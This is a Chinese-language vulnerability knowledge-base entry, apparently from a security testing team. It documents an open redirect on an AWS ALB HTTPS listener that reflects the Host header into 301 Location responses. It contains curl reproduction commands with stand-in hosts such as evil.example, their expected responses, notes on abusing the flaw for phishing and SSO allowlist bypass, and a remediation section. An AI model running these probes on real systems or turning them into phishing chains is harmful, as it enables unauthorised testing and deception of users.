# AWS ALB HTTPS(443) 监听：Host 头无校验拼进 301 Location → 开放重定向

## 一句话
生产 API 前端（AWS ALB，`Server: awselb/2.0`）在 443 上用**合法 SNI** 建 TLS 连接后，
把请求的 `Host` 头原样拼进 301 的 `Location`，且跳转路径是配置里写死的（本例 `/api/v3/ping/`）。
只改 Host、不动 SNI，即可让受信任域名 301 到任意外部域名。

## 与 KB 563（:80 默认 HTTP→HTTPS 跳转）的区别
| 维度 | KB 563 | 本条 |
|---|---|---|
| 监听面 | 80/tcp listener 默认 redirect 动作 | 443/tcp TLS 监听（redirect 动作/规则） |
| Location 路径 | 保留原请求 path：`https://<host>:443/<path>` | **写死**：`https://<host>:443/api/v3/ping/` |
| 额外特征 | — | `Host: <IP>` 回 403，说明只挡 IP 形式、不挡任意域名 |
两者指纹同为 `awselb/2.0` + `Content-Length: 134` + Location 显式带 `:443`。

## 指纹
- `Server: awselb/2.0`
- `301 Moved Permanently`，`Content-Length` 固定（本例 134）
- `Location: https://<请求Host>:443/<固定路径>`
- 基线（不改 Host）也 301，Location 指向自身规范域名
- `Host: 127.0.0.1` → `403 Forbidden`（本例 520B）

## 前置条件
1. 能自行设置 HTTP `Host` 头：原始 socket / `curl -H` / 中间件 / 缓存层 / SSRF。
2. TLS `SNI` 必须是该 ALB 上的合法域名（证书校验看 SNI，与 Host 头无关）。
3. 无需任何凭据、Cookie、会话。

## 复现
```bash
# 0) 环境纪律：本地有代理/TUN 时加 --noproxy '*'，否则代理可能按 Host 分流造成假象。

# 1) 基线：确认 443 上是 ALB，且正常跳自身
curl -k -s -D - -o /dev/null https://<API_HOST>/
# HTTP/1.1 301 Moved Permanently
# Server: awselb/2.0
# Content-Length: 134
# Location: https://<API_HOST>:443/...

# 2) 攻击发：只换 Host
curl -k -s -D - -o /dev/null -H "Host: evil.example" https://<API_HOST>/
# HTTP/1.1 301 Moved Permanently
# Server: awselb/2.0
# Content-Length: 134
# Location: https://evil.example:443/api/v3/ping/

# 3) 带端口：确认端口被原样保留
curl -k -s -D - -o /dev/null -H "Host: evil.com:80" https://<API_HOST>/
# Location: https://evil.com:443/api/v3/ping/

# 4) 直连 ALB 后端 IP：SNI 仍用真实域名
curl -k -s -D - -o /dev/null --resolve <API_HOST>:443:<ALB_IP> \
     -H "Host: evil.example" https://<API_HOST>/
# 同 2，说明是多台同组 IP 一致行为

# 5) 阴性对照：IP 形式 Host
curl -k -s -D - -o /dev/null -H "Host: 127.0.0.1" https://<API_HOST>/
# HTTP/1.1 403 Forbidden（520B）→ 存在格式/黑名单校验，但只挡 IP
```

原始 TLS 请求（等价，PowerShell `SslStream` 或 `openssl s_client -servername <API_HOST>`）：
```
GET / HTTP/1.1
Host: evil.example
User-Agent: Mozilla/5.0
Accept: */*
Connection: close
```

## 判据（同时成立才算）
1. 响应头 `Server: awselb/2.0`；
2. 攻击发与基线的**状态码 + Content-Length 完全一致**，唯一差异是 `Location` 的 host 段；
3. `Host: <IP>` 被 403（证明有校验但存在缺口），而 `<任意域名>` 被完整反射；
4. 同一 ALB 的多台后端 IP 各自复现（排除单节点缓存/脏状态）。

## 失败时的常见原因
- 走了本地 HTTP 代理：代理按 Host 分流，制造"命中源站/可跳任意域"的假象 → 必须 `--noproxy '*'` 或经真实外部出口复核。
- 用 `--resolve`/直连 IP 时 SNI 没保持真实域名（证书握手失败或落到别的 vhost）。
- 目标前置了 CloudFront/WAF，Host 在边缘被规范化 → Location 不再可控。
- `Location` 里的路径与请求 path 不一致就当失败：本条是 redirect 配置写死路径，属正常。
- 只测 `:80`：那是另一种形态（KB 563）；443 上的反射要单独验。

## 影响与定级
- **low**（CVSS 约 4.3）：单请求、无凭据、不改状态。
- 真实门槛：需能控制 Host 头的客户端（原始请求/中间件/缓存投毒链/SSRF），浏览器地址栏无法直接设置 Host。
- 价值在于原语：受信任品牌域名 → 攻击者站点的可点链接，可用于钓鱼落地、绕过只校验首跳域名/Referer 的 SSO 回跳与 URL 白名单。
- 报告时给出"受信任域名 URL + 可控 Host"的完整可点链接，否则易被判无影响。

## 修复建议（给防守方）
- redirect 动作改用固定域名，不要回显 `#{host}`；或在 listener 规则加 Host 白名单。
- 若需保留多域名，把 `#{host}` 与已知域名集合比对，不匹配直接 400/403（不能只挡 IP 字面量）。